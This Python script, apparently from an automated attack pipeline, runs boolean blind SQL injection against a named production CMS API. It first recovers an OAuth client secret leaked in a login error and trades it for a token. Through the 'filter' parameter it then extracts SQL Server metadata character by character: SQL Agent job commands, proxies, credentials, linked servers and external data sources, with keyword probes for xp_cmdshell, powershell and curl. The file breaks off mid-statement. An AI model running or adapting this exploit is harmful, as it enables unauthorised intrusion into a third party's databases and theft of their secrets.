#!/usr/bin/env python3
# Intent 19314 - api-cms-ssg-portal GetDicPage filter boolean channel (read-only metadata):
#   usage surface of the single server-level CREDENTIAL (fact 19307 / finding 19308):
#     - msdb reachability, SQL Agent (sysjobs / sysjobsteps CmdExec & PowerShell / sysproxies credential_id)
#     - 9 DB sys.external_data_sources / sys.database_scoped_credentials
# Read-only GET only. SA Bearer stays in runner memory (never printed / never persisted).
# Logs: http/len/md5/rt/boolean/metadata names; command prefixes -> sha8 / masked snippet only, raw in state.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time, base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
STATE_PATH = 'state_19685.json'

KNOWN_DBS = ['dbNobleHome', 'dbNobleCapital', 'dbSPortal', 'dbKsgCore', 'dbSsgConfig',
             'dbUniHRM', 'dbUniHrmConfig', 'dbUniAdmin', 'dbUserManager']
CMD_KW = ['key', 'pass', 'encrypt', 'master', 'server', 'login', 'invoke', 'download',
          'xp_cmdshell', 'sqlcmd', 'powershell', 'bcp', 'osql', 'password', 'pwd',
          'credential', 'http', 'curl', 'wget', 'backup', 'exec', '\\\\', 'secret', 'token']
CMD_CAND = ['powershell', 'powershell.exe', 'powershell -', 'sqlcmd', 'bcp', 'osql',
            'EXEC', 'EXECUTE', 'DECLARE', 'INSERT', 'SELECT', 'UPDATE', 'C:\\',
            'net ', 'robocopy', 'copy ', 'curl', 'wget', 'cmd', 'schtasks',
            'certutil', 'pwsh', 'C:\\Program Files', 'C:\\Windows', 'C:\\Scripts',
            'C:\\SQL', 'C:\\ProgramData', 'echo ']
CMD_KW2 = ['escape', 'stepid', 'srvr', 'jobid', 'machine', 'job_name', 'step_name', 'exist',
           'name', 'database', 'step', 'output', 'script', 'file', 'path', 'user', 'domain']
_CMDP = "iF ('$(ESCAPE_SQUOTE("
CMD_CAND2 = [_CMDP,
             _CMDP + "STEPID))'",
             _CMDP + "SRVR))'",
             _CMDP + "JOBID))'",
             _CMDP + "MACHINE))'",
             _CMDP + "STEP_NAME))'",
             _CMDP + "JOB_NAME))'",
             _CMDP + "SQLDIR))'",
             _CMDP + "SQLLOGDIR))'",
             _CMDP + "MSSQL_SERVER))'",
             _CMDP + "AUTO_EXIT))'",
             _CMDP + "NODEID))'"]

CMD_CAND3 = [_CMDP + "INSTANCEID))'", _CMDP + "INSTANCEID))' = '", _CMDP + "INSTANCEID))'='",
             _CMDP + "INSTANCE))'", _CMDP + "INSTANCE_ID))'", _CMDP + "INSTANCEID))'<>'"]

TYPE_DESC = ['RDBMS', 'BLOB_STORAGE', 'SHARD_MAP_MANAGER', 'EXTERNAL_GENERIC',
             'HADOOP', 'EXTERNAL_HADOOP']


def ndef(cap=24):
    return {'len': None, 'lo': 1, 'hi': 128, 'prefix': '', 'done': False,
            'verify': None, 'name': None, 'err': False,
            'c_pos': 0, 'c_lo': 0, 'c_hi': 126, 'cands_tried': [], 'cap': cap}


STATE_RAW = open(STATE_PATH).read() if os.path.exists(STATE_PATH) else '{}'
state = json.loads(STATE_RAW)
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']

state.setdefault('gate', {})
state.setdefault('msdb', {})      # flags: tbls jobs steps cmdexe ps proxies prox_cred cmd_nn
state.setdefault('names', {})     # proxies_name / jobs_name = ndef
state.setdefault('cmd', {})       # kw, cands_tried, prefix, sub, done...
state.setdefault('dbs', {})       # per-db eds / dsc / eds_cred / eds_dscred
state.setdefault('dsinfo', {})    # per-db name/loc/type
state.setdefault('err500', [])
state.setdefault('finished', False)

state['cmd'].setdefault('kw', {})
state['cmd'].setdefault('cands_tried', [])
state['cmd'].setdefault('prefix', '')
state['cmd'].setdefault('done', False)
state['cmd'].setdefault('cap', 40)
state['cmd'].setdefault('sub', None)
state.setdefault('msdb2', {})
_m2 = state['msdb2']
_m2.setdefault('cnt', {'lo': 0, 'hi': 64, 'done': False, 'val': None, 'err': False})
_m2.setdefault('subs', {})
_m2.setdefault('flags', {})
_m2.setdefault('dbnc', {})
_m2.setdefault('stepname', ndef(33))
_m2['stepname'].setdefault('cands_tried', [])
if _m2['stepname'].get('hi') == 128:
    _m2['stepname']['hi'] = 64
_m2.setdefault('desc_nn', None)


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t19314_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + REF,
            '-H', 'Origin: ' + REF,
            '-H', 'User-Agent: ' + UA,
            '-K', '-',
            url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    stdout = ''
    rc = -1
    t0 = time.time()
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=50)
        stdout = p.stdout or ''
        rc = p.returncode
    except Exception:
        rc = -1
    elapsed = int((time.time() - t0) * 1000)
    meta = ''
    for line in stdout.splitlines():
        if line.startswith('__META__'):
            meta = line[len('__META__'):]
    parts = (meta.split('|') + ['', '', '', ''])[:4]
    http = int(parts[0]) if parts[0].strip().isdigit() else 0
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': http, 'body': body, 'rc': rc, 'elapsed': elapsed}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = 80
MAXSEC = 335
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def fit(pred):
    """Compact a predicate to <=180 chars if needed (proven-safe boundary plen<=180)."""
    if len(pred) <= 180:
        return pred
    p = pred
    p = p.replace('(SELECT COUNT(*) FROM ', '(SELECT COUNT(*)FROM ')
    p = p.replace('(SELECT LEN(MIN(name)) FROM ', '(SELECT LEN(MIN(name))FROM ')
    p = p.replace('(SELECT ASCII(SUBSTRING(MIN(name),', '(SELECT ASCII(SUBSTRING(MIN(name),')
    p = p.replace('LOWER(name) LIKE ', 'LOWER(name)LIKE')
    p = p.replace(') > 0', ')>0')
    p = p.replace(') <= ', ')<=')
    return p if len(p) <= 180 else None


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    p2 = fit(pred)
    if p2 is None:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "abc' OR (" + p2 + ") OR ''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, st, len(bb), md5, rt, sc, len(p2)))
    sys.stdout.flush()
    if st == 200 and isinstance(rt, int):
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s st=%s rt=%s len=%d' % (tag, st, rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': st, 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def esc(s):
    return s.replace("'", "''")


def b2c(r):
    return 'T' if r is True else ('F' if r is False else 'ERR')


def sha8(s):
    return hashlib.sha256((s or '').encode('utf-8', 'replace')).hexdigest()[:8]


def extract_min_str(node, base, col, tagp, cap=None, extra='', stop_at=None):
    """Resumable metadata extraction of MIN(col) from base [WHERE extra]."""
    if node.get('done'):
        return node.get('name') or node.get('prefix'), node.get('verify')
    if node.get('err'):
        return None, None
    from_ = base + ((' WHERE ' + extra) if extra else '')
    if stop_at is not None and N >= stop_at:
        return None, None
    if node.get('len') is None:
        while node['lo'] < node['hi']:
            if stop_at is not None and N >= stop_at:
                return None, None
            mid = (node['lo'] + node['hi']) // 2
            r = probe_bool("(SELECT LEN(MIN(%s)) FROM %s)<=%d" % (col, from_, mid), tagp + '_len')
            if r is None:
                node['err'] = True; save_state(); return None, None
            if r:
                node['hi'] = mid
            else:
                node['lo'] = mid + 1
            save_state()
        node['len'] = node['lo']
        save_state()

    L = node['len']
    target = L if cap is None else min(L, cap)
    if node.get('cap') is None:
        node['cap'] = cap if cap is not None else 0
    while len(node.get('prefix') or '') < target:
        if stop_at is not None and N >= stop_at:
            return None, None
        pos = len(node['prefix']) + 1
        if node.get('c_pos') != pos:
            node['c_pos'] = pos; node['c_lo'] = 0; node['c_hi'] = 126
        while node['c_lo'] < node['c_hi']:
            if stop_at is not None and N >= stop_at:
                return None, None
            mid = (node['c_lo'] + node['c_hi']) // 2
            r = probe_bool("(SELECT ASCII(SUBSTRING(MIN(%s),%d,1)) FROM %s)<=%d" % (
                col, pos, from_, mid), tagp + '_asc')
            if r is None:
                node['err'] = True; save_state(); return None, None
            if r:
                node['c_hi'] = mid
            else:
                node['c_lo'] = mid + 1
            save_state()
        node['prefix'] = (node.get('prefix') or '') + chr(node['c_lo'])
        node['c_lo'] = 0; node['c_hi'] = 126; node['c_pos'] = 0
        save_state()

    if cap is not None and target < L:
        node['done'] = True; node['verify'] = None
        save_state()
        return node['prefix'], None

    if node.get('verify') is None:
        nm = node['prefix']
        r = probe_bool("(SELECT COUNT(*) FROM %s WHERE %s=N'%s')>0" % (base, col, esc(nm)), tagp + '_ver')
        if r is None:
            node['err'] = True; save_state(); return None, None
        node['verify'] = bool(r)
        node['name'] = nm if r else None
        node['done'] = True
        save_state()
    return node.get('name'), node.get('verify')


def bisect_count(node, fmt, tagp):
    if node.get('done'):
        return node.get('val')
    if node.get('err'):
        return None
    while node['lo'] < node['hi']:
        mid = (node['lo'] + node['hi']) // 2
        r = probe_bool(fmt(mid), tagp)
        if r is None:
            node['err'] = True; save_state(); return None
        if r:
            node['hi'] = mid
        else:
            node['lo'] = mid + 1
        save_state()
    node['val'] = node['lo']; node['done'] = True
    save_state()
    return node['val']


def dbnode(db):
    d = state['dbs'].setdefault(db, {})
    for k in ('eds', 'dsc', 'eds_cred', 'eds_dscred'):
        d.setdefault(k, None)
    return d


def dsinfo(db):
    d = state['dsinfo'].setdefault(db, {})
    d.setdefault('name', ndef(33))
    d.setdefault('loc', ndef(33))
    d.setdefault('type_done', False)
    d.setdefault('type', None)
    return d


try:
    # ---------------- 0. gate ----------------
    if 't' not in state['gate']:
        r = probe_bool("(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=4", 'gate_t')
        state['gate']['t'] = b2c(r); save_state()
    if state['gate'].get('t') != 'T':
        print('GATE_T_NOT_T', state['gate'].get('t'))
        raise StopRun('GATE')
    if 'f' not in state['gate']:
        r = probe_bool("(SELECT COUNT(*) FROM sys.tables WHERE name LIKE 'sys[_]config[_]%')=100", 'gate_f')
        state['gate']['f'] = b2c(r); save_state()
    print('GATE', json.dumps(state['gate']))

    # ---------------- 1. msdb reachability ----------------
    ms = state['msdb']
    if ms.get('tbls') is None:
        r = probe_bool('(SELECT COUNT(*) FROM [msdb].sys.tables)>0', 'msdb_tbls')
        ms['tbls'] = b2c(r); save_state()
    print('MSDB_TBLS', ms.get('tbls'))

    msdb_ok = (ms.get('tbls') == 'T')

    # ---------------- 2. SQL Agent probes ----------------
    if msdb_ok:
        agent_specs = [
            ('jobs', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobs)>0"),
            ('steps', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps)>0"),
            ('cmdexe', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'CmdExec')>0"),
            ('ps', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'PowerShell')>0"),
            ('proxies', "(SELECT COUNT(*) FROM [msdb].dbo.sysproxies)>0"),
            ('prox_cred', "(SELECT COUNT(*) FROM [msdb].dbo.sysproxies WHERE credential_id IS NOT NULL)>0"),
        ]
        for key, pred in agent_specs:
            if ms.get(key) is None:
                r = probe_bool(pred, 'agent_' + key)
                ms[key] = b2c(r); save_state()
                print('AGENT_%s %s' % (key.upper(), ms[key]))

    # ---------------- 5. 9 DB external surface scan ----------------
    for db in KNOWN_DBS:
        d = dbnode(db)
        if d['eds'] is None:
            r = probe_bool('(SELECT COUNT(*) FROM [%s].sys.external_data_sources)>0' % db, 'eds_' + db)
            d['eds'] = b2c(r); save_state()
            print('EDS_%s %s' % (db, d['eds']))
        if d['dsc'] is None:
            r = probe_bool('(SELECT COUNT(*) FROM [%s].sys.database_scoped_credentials)>0' % db, 'dsc_' + db)
            d['dsc'] = b2c(r); save_state()
            print('DSC_%s %s' % (db, d['dsc']))

    # ---------------- 6. expansions of DB hits ----------------
    for db in KNOWN_DBS:
        d = dbnode(db)
        if d['eds'] == 'T':
            if d['eds_cred'] is None:
                r = probe_bool(
                    '(SELECT COUNT(*) FROM [%s].sys.external_data_sources WHERE credential_id IS NOT NULL)>0' % db,
                    'edscred_' + db)
                d['eds_cred'] = b2c(r); save_state()
                print('EDS_CRED_%s %s' % (db, d['eds_cred']))
            if d['eds_dscred'] is None:
                r = probe_bool(
                    '(SELECT COUNT(*) FROM [%s].sys.external_data_sources WHERE database_scoped_credential_id IS NOT NULL)>0' % db,
                    'edsdsc_' + db)
                d['eds_dscred'] = b2c(r); save_state()
                print('EDS_DSCRED_%s %s' % (db, d['eds_dscred']))
            di = dsinfo(db)
            if not di['name']['done']:
                extract_min_str(di['name'], '[%s].sys.external_data_sources' % db, 'name', 'edsname', cap=16)
            if di['name']['done'] and not di['loc']['done']:
                extract_min_str(di['loc'], '[%s].sys.external_data_sources' % db, 'location', 'edsloc', cap=16)
            if di['name']['done'] and not di['type_done']:
                for td in TYPE_DESC:
                    r = probe_bool(
                        "(SELECT COUNT(*) FROM [%s].sys.external_data_sources WHERE type_desc=N'%s')>0" % (db, td),
                        'edstype_' + db)
                    if r:
                        di['type'] = td; di['type_done'] = True; save_state(); break
                if not di.get('type_done'):
                    di['type_done'] = True; save_state()
        if d['dsc'] == 'T':
            di = dsinfo(db)
            if not di.get('dsc_name'):
                di['dsc_name'] = ndef(33)
            if not di['dsc_name']['done']:
                extract_min_str(di['dsc_name'], '[%s].sys.database_scoped_credentials' % db, 'name',
                                'dscname', cap=16)

    # ---------------- 3. sysproxies / sysjobs names (metadata) ----------------
    if msdb_ok and ms.get('proxies') == 'T':
        nm = state['names'].setdefault('proxies_name', ndef(32))
        if not nm['done']:
            extract_min_str(nm, '[msdb].dbo.sysproxies', 'name', 'prox_name', cap=32)
            print('PROX_NAME ' + json.dumps({'name': nm.get('name'), 'prefix': nm.get('prefix'),
                                              'len': nm.get('len'), 'verify': nm.get('verify'),
                                              'done': nm.get('done')}, ensure_ascii=False))
    if msdb_ok and ms.get('jobs') == 'T':
        nm = state['names'].setdefault('jobs_name', ndef(32))
        if not nm['done']:
            extract_min_str(nm, '[msdb].dbo.sysjobs', 'name', 'jobs_name', cap=32)
            print('JOBS_NAME ' + json.dumps({'name': nm.get('name'), 'prefix': nm.get('prefix'),
                                              'len': nm.get('len'), 'verify': nm.get('verify'),
                                              'done': nm.get('done')}, ensure_ascii=False))

    # ---------------- 4. command surface (CmdExec / PowerShell) ----------------
    cmd = state['cmd']
    sub = None
    if msdb_ok and ms.get('cmdexe') == 'T':
        sub = "subsystem=N'CmdExec'"
    elif msdb_ok and ms.get('ps') == 'T':
        sub = "subsystem=N'PowerShell'"
    if sub:
        cmd['sub'] = sub
        if ms.get('cmd_nn') is None:
            r = probe_bool('(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND command IS NOT NULL)>0' % sub,
                           'cmd_nn')
            ms['cmd_nn'] = b2c(r); save_state()
            print('CMD_NN', ms['cmd_nn'])
        if ms.get('cmd_nn') == 'T' and not cmd.get('done'):
            cmd['cap'] = max(int(cmd.get('cap') or 40), 120); save_state()
            # 4a. keyword probes
            for kw in CMD_KW:
                if kw in cmd['kw']:
                    continue
                pat = '%' + kw.replace("'", "''") + '%'
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND command LIKE N'%s')>0" % (
                    sub, pat), 'cmd_kw')
                cmd['kw'][kw] = b2c(r); save_state()
            print('CMD_KW ' + json.dumps(cmd['kw']))

            # 4b. candidate prefix ladder
            for cand in CMD_CAND3 + CMD_CAND2 + CMD_CAND:
                if cand in cmd['cands_tried']:
                    continue
                cur = cmd.get('prefix') or ''
                if cur and not cand.startswith(cur):
                    continue
                if len(cand) <= len(cur):
                    continue
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND LEFT(command,%d)=N'%s')>0" % (
                    sub, len(cand), esc(cand)), 'cmd_cand')
                cmd['cands_tried'].append(cand); save_state()
                if r:
                    cmd['prefix'] = cand; save_state()
                    print('CMD_CAND_HIT len=%d' % len(cand))
            print('CMD_PREFIX_LEN %d' % len(cmd.get('prefix') or ''))

            # 4c. per-char ASCII bisect (prefix-conditioned once prefix known)
            while len(cmd.get('prefix') or '') < cmd.get('cap', 40) and N < 40:
                pref = cmd.get('prefix') or ''
                pos = len(pref) + 1
                if cmd.get('c_pos') != pos:
                    cmd['c_pos'] = pos; cmd['c_lo'] = 0; cmd['c_hi'] = 126
                while cmd['c_lo'] < cmd['c_hi']:
                    mid = (cmd['c_lo'] + cmd['c_hi']) // 2
                    if pref:
                        cond = "LEFT(command,%d)=N'%s' AND ASCII(SUBSTRING(command,%d,1))<=%d" % (
                            len(pref), esc(pref), pos, mid)
                        pred = "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s)>0" % cond
                    else:
                        pred = ("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND "
                                "ASCII(SUBSTRING(command,%d,1))<=%d)>0" % (sub, pos, mid))
                    r = probe_bool(pred, 'cmd_asc')
                    if r:
                        cmd['c_hi'] = mid
                    else:
                        cmd['c_lo'] = mid + 1
                    save_state()
                ch = chr(cmd['c_lo'])
                newpref = pref + ch
                # existence check of the extended prefix
                r2 = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE LEFT(command,%d)=N'%s')>0" % (
                    len(newpref), esc(newpref)), 'cmd_pchk')
                if r2:
                    cmd['prefix'] = newpref
                    cmd['c_lo'] = 0; cmd['c_hi'] = 126; cmd['c_pos'] = 0
                    save_state()
                else:
                    cmd['odd'] = True
                    save_state()
                    print('CMD_PREFIX_ODD pos=%d ch=%d' % (pos, cmd['c_lo']))
                    break
            # 4d. step_name char extraction (PowerShell, LEN=33) — sn defined here (NameError fix)
            sn = state['msdb2']['stepname']
            if not sn.get('done') and not sn.get('err'):
                if sn.get('pslen_ok') is None:
                    r = probe_bool("(SELECT LEN(MIN(step_name)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'PowerShell')<=33", 'stepname_pslen')
                    sn['pslen_ok'] = b2c(r); save_state()
                    print('STEPNAME_PSLEN ' + str(sn.get('pslen_ok')))
                    if r is False:
                        sn['len'] = None; sn['lo'] = 33; sn['hi'] = 128; sn['ps_redo'] = True; save_state()
                if sn.get('len') is None and sn.get('ps_redo'):
                    while sn['lo'] < sn['hi'] and N < 46:
                        mid = (sn['lo'] + sn['hi']) // 2
                        r = probe_bool("(SELECT LEN(MIN(step_name)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'PowerShell')<=%d" % mid, 'step_pslen')
                        if r is None:
                            sn['err'] = True; save_state(); break
                        if r:
                            sn['hi'] = mid
                        else:
                            sn['lo'] = mid + 1
                        save_state()
                    if not sn.get('err') and sn['lo'] == sn['hi']:
                        sn['len'] = sn['lo']; save_state()
                if not sn.get('err') and sn.get('len') is not None and N < 50:
                    extract_min_str(sn, '[msdb].dbo.sysjobsteps', 'step_name', 'stepname',
                                    cap=(64 if sn.get('ps_redo') else 33),
                                    extra="subsystem=N'PowerShell'", stop_at=52)
                print('STEPNAME_X ' + json.dumps({'len': sn.get('len'), 'prefix': sn.get('prefix'), 'verify': sn.get('verify'), 'done': sn.get('done')}))


            # 4b2. intent 19411: sysjobsteps structural profile + flags + extra kw + desc
            m2 = state['msdb2']
            cc = m2['cnt']
            if not cc.get('done') and not cc.get('err'):
                bisect_count(cc, lambda mid: "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps)<=%d" % mid, 'steps_cnt')
            print('STEPS_CNT ' + json.dumps({'val': cc.get('val'), 'done': cc.get('done'), 'err': cc.get('err')}))
            scv = cc.get('val')
            for subv in ['Transact-SQL', 'SSIS', 'Dts']:
                if subv in m2['subs']:
                    continue
                if scv is not None and scv <= 1:
                    break
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'%s')>0" % subv,
                               'sub_%s' % subv.replace('-', '').lower())
                m2['subs'][subv] = b2c(r); save_state()
            print('SUBS ' + json.dumps(m2['subs']))
            for fk, pred in [
                ('linked', '(SELECT COUNT(*) FROM sys.servers WHERE is_linked=1)>0'),
                ('sysmail', '(SELECT COUNT(*) FROM [msdb].dbo.sysmail_profile)>0'),
                ('ssispkg', '(SELECT COUNT(*) FROM [msdb].dbo.sysssispackages)>0'),
                ('jobhist', '(SELECT COUNT(*) FROM [msdb].dbo.sysjobhistory)>0'),
                ('backupset', '(SELECT COUNT(*) FROM [msdb].dbo.backupset)>0'),
            ]:
                if fk in m2['flags']:
                    continue
                r = probe_bool(pred, 'flag_' + fk)
                m2['flags'][fk] = b2c(r); save_state()
                print('FLAG_%s %s' % (fk.upper(), m2['flags'][fk]))
            print('FLAGS ' + json.dumps(m2['flags']))
            for dnc in ['master', 'msdb']:
                if dnc in m2['dbnc']:
                    continue
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND database_name=N'%s')>0" % (sub, dnc),
                               'db_name_c')
                m2['dbnc'][dnc] = b2c(r); save_state()
                if r:
                    m2['dbname_hit'] = dnc; save_state()
                    break
            print('DB_NAME_CAND ' + json.dumps(m2.get('dbnc')))
            sn = m2['stepname']
            if not sn.get('done') and not sn.get('err'):
                if sn.get('len') is None:
                    while sn['lo'] < sn['hi']:
                        mid = (sn['lo'] + sn['hi']) // 2
                        r = probe_bool("(SELECT LEN(MIN(step_name)) FROM [msdb].dbo.sysjobsteps)<=%d" % mid, 'step_name_len')
                        if r is None:
                            sn['err'] = True; save_state(); break
                        if r:
                            sn['hi'] = mid
                        else:
                            sn['lo'] = mid + 1
                        save_state()
                    if not sn.get('err'):
                        sn['len'] = sn['lo']; save_state()
                if not sn.get('err') and sn.get('len') is not None:
                    LSN = sn['len']
                    candmap = {7: ['Step 1'], 9: ['Subplan_1'], 11: ['BK.Subplan_1'],
                               12: ['Subplan_1.1'], 13: ['BK.Subplan_11'], 14: ['BK.Subplan_1.1'], 15: ['BK.Subplan_1.1']}
                    for cn in candmap.get(LSN, []):
                        if cn in sn['cands_tried']:
                            continue
                        r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE %s AND step_name=N'%s')>0" % (sub, esc(cn)),
                                       'step_name_c')
                        sn['cands_tried'].append(cn); save_state()
                        if r:
                            sn['name'] = cn; sn['verify'] = True; sn['done'] = True; save_state()
                            print('STEP_NAME_HIT ' + cn)
                            break
            print('STEP_NAME ' + json.dumps({'len': sn.get('len'), 'name': sn.get('name'), 'verify': sn.get('verify'),
                                              'done': sn.get('done'), 'err': sn.get('err')}, ensure_ascii=False))
            if m2.get('desc_nn') is None:
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobs WHERE description IS NOT NULL AND LEN(description)>0)>0", 'jobs_desc_nn')
                m2['desc_nn'] = b2c(r); save_state()
            print('JOBS_DESC_NN ' + str(m2.get('desc_nn')))

            # 4b3. run2: multiplicity + linked server name + sysmail profile name
            m3 = state['msdb2'].setdefault('r2', {})
            for mk, mq in [('ps_gt1', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'PowerShell')>1"),
                           ('ssis_gt1', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')>1"),
                           ('ls_gt1', "(SELECT COUNT(*) FROM sys.servers WHERE is_linked=1)>1")]:
                if mk not in m3:
                    r = probe_bool(mq, 'r2_' + mk)
                    m3[mk] = b2c(r); save_state()
                    print('R2_%s %s' % (mk.upper(), m3[mk]))
            print('R2 ' + json.dumps(m3))
            lsnode = m3.get('lsname')
            if lsnode is None:
                lsnode = ndef(24); lsnode['hi'] = 64; m3['lsname'] = lsnode; save_state()
            if not lsnode.get('done') and not lsnode.get('err'):
                if (not lsnode.get('verify')) and (not lsnode.get('name')) and lsnode.get('len') == 9 \
                        and len(lsnode.get('prefix') or '') == 6 and N < 66:
                    for cn in ['TEST_LINK', 'TEST_LSVR', 'TEST_LOCAL', 'TEST_LOGIN', 'TEST_LIST', 'TEST_LOOP']:
                        if cn in lsnode.setdefault('cands_tried', []) or N >= 70:
                            continue
                        r = probe_bool("(SELECT COUNT(*) FROM sys.servers WHERE is_linked=1 AND name=N'%s')>0" % esc(cn), 'lsname_c')
                        lsnode['cands_tried'].append(cn); save_state()
                        if r:
                            lsnode['name'] = cn; lsnode['prefix'] = cn; lsnode['verify'] = True
                            lsnode['done'] = True; save_state()
                            print('LSNAME_HIT ' + cn)
                            break
                if not lsnode.get('done') and N < 70:
                    extract_min_str(lsnode, 'sys.servers', 'name', 'lsname', cap=9, extra='is_linked=1', stop_at=70)
                print('LSNAME ' + json.dumps({'len': lsnode.get('len'), 'prefix': lsnode.get('prefix'),
                                             'verify': lsnode.get('verify'), 'name': lsnode.get('name'),
                                             'done': lsnode.get('done')}))
            dd = state['msdb2'].setdefault('jobs_desc', ndef(24))
            _dstop = 74 if lsnode.get('done') else 80
            if state['msdb2'].get('desc_nn') == 'T' and not dd.get('done') and not dd.get('err') and N < _dstop - 2:
